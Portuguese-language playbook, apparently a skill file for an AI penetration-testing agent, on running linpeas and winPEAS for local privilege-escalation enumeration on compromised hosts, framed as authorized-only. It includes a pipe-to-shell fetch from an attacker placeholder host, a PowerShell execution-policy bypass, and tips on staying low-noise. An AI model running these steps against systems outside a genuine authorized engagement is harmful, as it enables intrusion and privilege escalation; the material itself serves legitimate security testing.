---
name: peass
description: Estrutura exata de uso do PEASS-ng (linpeas.sh no Linux, winPEASx64.exe / winPEAS.ps1 / winPEAS.bat no Windows) para enumeracao de escalada de privilegio local, servido de /opt/privesc.
license: Apache-2.0
metadata:
  author: anubis
  category: post-exploitation
---

# Playbook CLI do PEASS-ng (linpeas / winPEAS)

> Operacao autorizada e so. O conteudo aqui vale exclusivamente dentro do escopo e
> do RoE carregados em ``anubis.guard``. Alvo fora de escopo: encerre na hora.

## Quando usar
Assim que voce conquistar execucao de comando num host (Linux ou Windows) com uma
conta sem privilegio e quiser varrer de forma automatizada todos os caminhos de
escalada local numa unica passada. No Linux o PEASS cobre SUID, ``sudo``,
capabilities, cron, PATH e configuracoes fracas; no Windows ele levanta privilegios
de token, servicos mal configurados, credenciais em claro e caminhos gravaveis.
Trate a saida como ponto de partida, nunca como veredito final: o resultado
alimenta a conferencia manual feita pelas skills ``linux-privesc`` e
``windows-privesc``.

Serve tambem como triagem quando ha varios hosts e e preciso decidir onde investir
tempo: rode em cada um, compare os itens marcados em vermelho e priorize o host com
o vetor mais limpo.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host ja
  comprometido precisa estar in-scope antes de qualquer execucao.
- Diretorio gravavel no alvo (``/tmp``, ``/dev/shm`` no Linux; ``C:\Windows\Temp``
  ou o perfil do usuario no Windows) e o binario/script correspondente servido de
  ``/opt/privesc``.
- Perfil de ruido definido de antemao. O winPEAS e mais pesado e mais detectavel
  que o linpeas; quando o perfil pedir baixo ruido, prefira ``quiet`` e so os
  modulos necessarios.
- Arquitetura conferida antes de copiar o binario de Windows: ``winPEASx64.exe`` so
  roda em processo 64 bits. Em host ou shell de 32 bits, use o ``.bat`` ou o
  ``.ps1``.

## Procedimento
Binarios e scripts servidos pelo sandbox em ``/opt/privesc``:
``linpeas.sh``, ``winPEASx64.exe``, ``winPEAS.bat``, ``winPEAS.ps1``.

Docs oficiais:
- https://github.com/peass-ng/PEASS-ng
- https://peass-ng.github.io/PEASS-ng/

Linux (``linpeas.sh``):
```
# copie o script servido para o alvo e rode:
cp /opt/privesc/linpeas.sh /tmp/lp.sh && chmod +x /tmp/lp.sh
/tmp/lp.sh -a 2>&1 | tee /tmp/linpeas.txt     # -a = todos os checks
# sem tocar disco (via atacante alcancavel):
curl -fsSL http://<ATACANTE>/linpeas.sh | sh
```
Flags de alto sinal:
- ``-a`` roda todos os checks: e o mais completo e tambem o mais lento; reserve
  para quando houver tempo e o host ja estiver confirmado in-scope.
- ``-s`` modo superficial/silencioso, com menos checks pesados.
- ``-e`` habilita os checks estendidos; ``-o <modulos>`` restringe a execucao aos
  modulos indicados (util para repetir so a parte que interessa sem rodar tudo de
  novo).
- ``-L`` prioriza a coleta orientada a LinPEAS de longa duracao; ``-P <senha>``
  reusa uma senha ja conhecida nos testes que dependem dela (por exemplo
  ``sudo -l``).

Dica de leitura: redirecione sempre para arquivo com ``tee``. A saida colorida fica
dificil de reler no terminal, e o arquivo vira a evidencia bruta do comando.

Windows (``winPEASx64.exe`` / ``winPEAS.bat`` / ``winPEAS.ps1``):
```
winPEASx64.exe quiet                      # sem cores/banner, menos ruido
winPEASx64.exe systeminfo userinfo        # so os modulos indicados
powershell -ep bypass -f winPEAS.ps1
winPEAS.bat                               # quando so cmd esta disponivel
```
Flags/argumentos de alto sinal (winPEAS):
- ``quiet`` suprime banner e cores; ``log`` grava a saida em arquivo direto do
  proprio winPEAS, sem depender de redirecionamento do shell.
- modulos: ``systeminfo``, ``userinfo``, ``servicesinfo``, ``applicationsinfo``,
  ``processinfo``, ``filesinfo``, ``eventsinfo``. Combine so os que importam para o
  vetor que voce persegue em vez de rodar o scan inteiro.
- ``fast``/``searchfast`` encurta a busca por arquivos, reduzindo I/O e tempo de
  execucao; ``cmd`` exibe tambem comandos uteis ja montados.

Escolha de variante no Windows:
- ``winPEASx64.exe`` e o padrao quando voce tem como gravar e executar um ``.exe``.
- ``winPEAS.ps1`` via ``powershell -ep bypass -f`` serve quando o ``.exe`` nao
  executa e so ha PowerShell disponivel.
- ``winPEAS.bat`` e o fallback para quando so ha ``cmd.exe`` (cobre menos checks,
  mas roda em quase todo lugar).

Leitura da saida:
- Priorize o que vier marcado em vermelho/amarelo: sao os itens de alta
  probabilidade segundo a heuristica do PEASS.
- No Linux: SUID incomum, ``sudo -l`` permissivo, capabilities, cron gravavel e
  diretorios do PATH que voce controla.
- No Windows: ``SeImpersonate``/``SeAssignPrimaryToken``, unquoted service path,
  permissao fraca de servico (reconfiguravel), ``AlwaysInstallElevated`` e
  AutoLogon ou credenciais em claro no registro.

Regras criticas de correcao:
- Confirme manualmente todo vetor que o PEASS apontar antes de concluir: a
  heuristica gera falso positivo (pasta marcada como "gravavel" que na pratica tem
  DACL restritiva, SUID sem escape util no GTFOBins, servico "fraco" que o usuario
  atual nao consegue reconfigurar de fato).
- Salve a saida crua em arquivo (``tee`` no Linux, ``log`` no winPEAS) como
  evidencia, junto do comando exato que a gerou.
- winPEAS e barulhento: em perfil ``quiet`` combine ``quiet fast`` e so os modulos
  necessarios, ou substitua por enumeracao manual quando o perfil nao tolerar o
  ruido.

Recuperacao de falha:
- ``Permission denied`` ao executar: copie para diretorio gravavel e aplique
  ``chmod +x`` (Linux) ou rode via ``powershell -ep bypass`` (Windows).
- Saida truncada no terminal: redirecione para arquivo e recupere o arquivo; nunca
  dependa so do scrollback.
- ``winPEASx64`` bloqueado: tente ``winPEAS.ps1`` ou ``winPEAS.bat``, ou caia para
  enumeracao manual pelas skills de privesc.
- ``Exec format error``: binario de arquitetura errada; confira 32 vs 64 bits e
  escolha a variante correta.

Em caso de duvida, consulte web_search com:
`site:github.com peass-ng PEASS-ng <flag ou modulo>`

## Evidência a capturar
- Saida bruta do linpeas/winPEAS com o comando exato que a gerou,
- Timestamp e nome/versao do binario servido,
- O vetor de escalada identificado, vinculado ao ``exploitation_graph``.

## Saída esperada
Lista priorizada de vetores de escalada local do host, cada um confirmavel
manualmente pelas skills ``linux-privesc``/``windows-privesc``, com a saida crua
como evidencia.
